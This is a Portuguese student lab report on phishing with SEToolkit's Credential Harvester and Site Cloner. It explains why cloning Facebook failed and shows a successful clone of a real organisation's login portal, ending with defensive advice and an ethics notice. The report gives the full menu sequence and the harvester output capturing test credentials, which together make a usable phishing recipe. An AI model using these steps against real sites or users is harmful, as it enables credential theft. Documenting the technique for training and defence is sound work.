# 📄 Relatório Técnico: Phishing com SEToolkit — Da Tentativa ao Facebook à Validação com Página HTML Simples

- **Autora:** Nadia (`Black-Truth8`)
- **Data:** 24 de Dezembro de 2026
- **Ambiente:** Kali Linux (VirtualBox em modo Bridge — `192.168.1.14`) → Navegador Firefox (Vítima simulada em `192.168.1.11`)
- **Ferramenta:** Social-Engineer Toolkit (`setoolkit`) v8.1.3 (`Codename: Maverick`)
- **Objetivo:** Demonstrar a técnica de clonagem de página (`Credential Harvester Attack Method` + `Site Cloner`) e captura de credenciais fictícias em ambiente controlado de laboratório.

---

## 1. A Tentativa Inicial: Facebook e Instagram (e por que não funcionou)

### 1.1. O que foi configurado
Seguindo o roteiro original do desafio, o SEToolkit foi configurado para clonar `https://www.facebook.com` e `https://www.instagram.com`:

```text
set> 1 (Social-Engineering Attacks)
set> 2 (Website Attack Vectors)
set> 3 (Credential Harvester Attack Method)
set> 2 (Site Cloner)
set:webattack> IP address for the POST back in Harvester/Tabnabbing: 192.168.1.14
set:webattack> Enter the url to clone: https://www.facebook.com
```

### 1.2. Comportamento observado
- O SEToolkit clonou o HTML inicial, mas a página **não carregou** o formulário de login.
- O navegador exibiu a mensagem: *"Your browser is no longer supported"*.
- O servidor do SEToolkit capturou apenas parâmetros de telemetria (`event_id`, `client_start`, `weight`), sem nenhum campo de usuário ou senha.

### 1.3. Análise técnica da falha
As plataformas modernas de grande porte bloqueiam a clonagem estática por múltiplos mecanismos combinados:
1. **Detecção de navegador e User-Agent:** a verificação de compatibilidade no servidor/cliente rejeita o contexto estático capturado pelo clonador.
2. **Renderização dinâmica (SPA / React / Relay):** o formulário de login é montado via JavaScript com validação de tokens de sessão e CSRF dinâmicos, o que um clone HTML estático não reproduz.
3. **Proteções anti-phishing e CSP:** cabeçalhos de segurança (`Content-Security-Policy`, `X-Frame-Options`) e validação de origem impedem o funcionamento fora do domínio oficial.

**Conclusão parcial:** o Facebook moderno não é um alvo viável para clonagem estática pura via SEToolkit, o que evidencia a evolução das defesas contra phishing em grandes plataformas.

---

## 2. A Validação Prática: Clonagem de Página HTML Padrão

### 2.1. Escolha do alvo alternativo para o laboratório
Para validar o funcionamento técnico do `Credential Harvester` do SEToolkit em ambiente controlado, foi utilizado o portal `https://adbelem.org.br/entrar/`, que possui um formulário HTML padrão de login (campos de e-mail e senha sem carregamento dinâmico bloqueante).

### 2.2. Configuração no SEToolkit
```text
set> 1 (Social-Engineering Attacks)
set> 2 (Website Attack Vectors)
set> 3 (Credential Harvester Attack Method)
set> 2 (Site Cloner)
set:webattack> IP address for the POST back in Harvester/Tabnabbing [192.168.1.14]: 192.168.1.14
set:webattack> Enter the url to clone: https://adbelem.org.br/entrar/
```

O SEToolkit clonou a página e iniciou o servidor HTTP na porta `80` em `http://192.168.1.14`.

### 2.3. Simulação da vítima e captura
1. Em navegação privativa no navegador da máquina hospedeira (`192.168.1.11`), acessou-se `http://192.168.1.14`.
2. Foram inseridas credenciais **fictícias de teste**:
   - **E-mail:** `usuario@teste.com`
   - **Senha:** `senha123`
3. O terminal do SEToolkit registrou imediatamente a requisição `POST` e exportou o relatório em XML:

```text
[*] WE GOT A HIT! Printing the output:
PARAM: log=usuario@teste.com
POSSIBLE PASSWORD FIELD FOUND: pwd=senha123
PARAM: wp-submit=ENTRAR
PARAM: redirect_to=https://adbelem.org.br/painel/trilhas-plataforma/
POSSIBLE USERNAME FIELD FOUND: jet_login=1
[*] File in XML format exported to /root/.set/reports/2026-12-24 21:50:24.991397.xml
```

---

## 3. Comparativo Técnico

| Aspecto | Facebook (Roteiro Original) | Portal HTML Padrão (Validação) |
|---|---|---|
| **Clonagem** | HTML estático incompleto | HTML completo com formulário `<form>` padrão |
| **Carregamento no navegador** | Bloqueado (*"Your browser is no longer supported"*) | Funcional em `http://192.168.1.14` |
| **Captura de credenciais** | Não ocorreu (apenas telemetria) | Sim (`log=usuario@teste.com`, `pwd=senha123`) |
| **Proteções observadas** | Renderização dinâmica (React/JS), tokens, detecção de navegador | Sem bloqueio anti-clonagem estática |
| **Viabilidade para o laboratório** | Inviável para clonagem estática | Viável e validado |

---

## 4. Aprendizados e Contramedidas Defensivas

- **Para atacantes em simulações autorizadas (Red Team):** a clonagem estática depende diretamente da arquitetura do alvo; aplicações modernas em SPA/React exigem abordagens diferentes de um simples clone HTML.
- **Para defensores (Blue Team / Usuários):**
  - Verificar sempre a **URL exata** e a presença de **HTTPS válido** (no laboratório, a página falsa rodou em `http://192.168.1.14` com aviso *"Não seguro"*).
  - Adotar **autenticação multifator (MFA / FIDO2 / WebAuthn)**, que mitiga o impacto mesmo quando há captura de senha.
  - Implementar políticas rígidas de **CSP** e monitoramento de domínios similares.

---

> **Aviso Ético e Legal:** Este experimento foi conduzido exclusivamente em rede local isolada, utilizando credenciais fictícias (`usuario@teste.com`) e apenas para fins educacionais no âmbito da Formação Cibersegurança da DIO. O uso de técnicas de phishing contra alvos reais sem autorização explícita é crime (Art. 154-A do Código Penal Brasileiro).
